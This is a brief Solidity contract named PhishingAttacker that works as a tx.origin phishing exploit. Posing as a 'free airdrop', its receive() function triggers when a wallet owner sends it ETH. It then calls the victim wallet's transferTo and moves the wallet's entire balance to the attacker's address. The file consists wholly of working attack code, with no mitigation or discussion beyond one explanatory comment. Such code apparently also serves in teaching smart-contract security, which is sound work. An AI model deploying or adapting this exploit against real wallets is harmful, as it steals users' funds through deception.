// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IWallet {
    function transferTo(address payable to, uint256 amount) external;
}

/// @notice The "free airdrop" contract. When the wallet owner sends it ETH,
/// its receive() calls the wallet. The wallet sees tx.origin == owner.
contract PhishingAttacker {
    IWallet public immutable wallet;
    address payable public immutable attacker;

    constructor(address _wallet) {
        wallet = IWallet(_wallet);
        attacker = payable(msg.sender);
    }

    receive() external payable {
        wallet.transferTo(attacker, address(wallet).balance);
    }
}
